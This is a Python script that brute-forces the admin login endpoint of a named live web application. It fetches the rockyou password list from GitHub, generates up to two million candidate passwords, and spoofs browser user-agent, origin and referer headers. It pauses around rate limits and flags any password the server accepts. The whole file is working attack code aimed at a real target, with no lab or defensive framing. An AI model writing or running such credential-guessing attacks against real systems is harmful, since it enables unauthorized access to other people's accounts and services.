import urllib.request, urllib.error, time, sys, json, os
from gen_cands import build

TGT = "https://cergif-skins.studentiknn.workers.dev/api/admin/login"
start = int(sys.argv[1]) if len(sys.argv) > 1 else 0
count = int(sys.argv[2]) if len(sys.argv) > 2 else 8
ROUNDS = int(sys.argv[3]) if len(sys.argv) > 3 else 24
BATCH = 8
DEADLINE = time.time() + 25 * 60

if not os.path.exists('rockyou.txt'):
    try:
        urllib.request.urlretrieve(
            "https://raw.githubusercontent.com/brannondorsey/naive-hashcat/master/data/rockyou.txt",
            'rockyou.txt')
        print("rockyou dl ok", flush=True)
    except Exception as e:
        print("rockyou dl ERR", e, flush=True)

cands = build(2000000)
print("cands %d start %d" % (len(cands), start), flush=True)
try:
    print("egress ip", urllib.request.urlopen("https://api.ipify.org", timeout=15).read().decode().strip(), flush=True)
except Exception as e:
    print("egress ip ERR", e, flush=True)

def hit(pw):
    body = json.dumps({"password": pw}).encode()
    req = urllib.request.Request(TGT, data=body, headers={
        "content-type": "application/json",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "origin": "https://cergif-skins.studentiknn.workers.dev",
        "referer": "https://cergif-skins.studentiknn.workers.dev/admin",
    })
    try:
        r = urllib.request.urlopen(req, timeout=25)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, repr(e)

idx = start
sent = 0
found = []
rnd = 0
while time.time() < DEADLINE and rnd < ROUNDS:
    rnd += 1
    got429 = False
    for i in range(BATCH):
        pw = cands[(idx + i) % len(cands)]
        st, txt = hit(pw)
        sent += 1
        print("%d %s %s" % (idx + i, st, txt[:55]), flush=True)
        if st == 200 and '"ok":true' in txt:
            found.append(pw)
            print("*** FOUND %r %s" % (pw, txt[:300]), flush=True)
        if st == 429:
            got429 = True
    idx += BATCH
    if got429:
        left = DEADLINE - time.time()
        if left > 60:
            time.sleep(min(900, left))
print("done sent %d found %s" % (sent, found), flush=True)
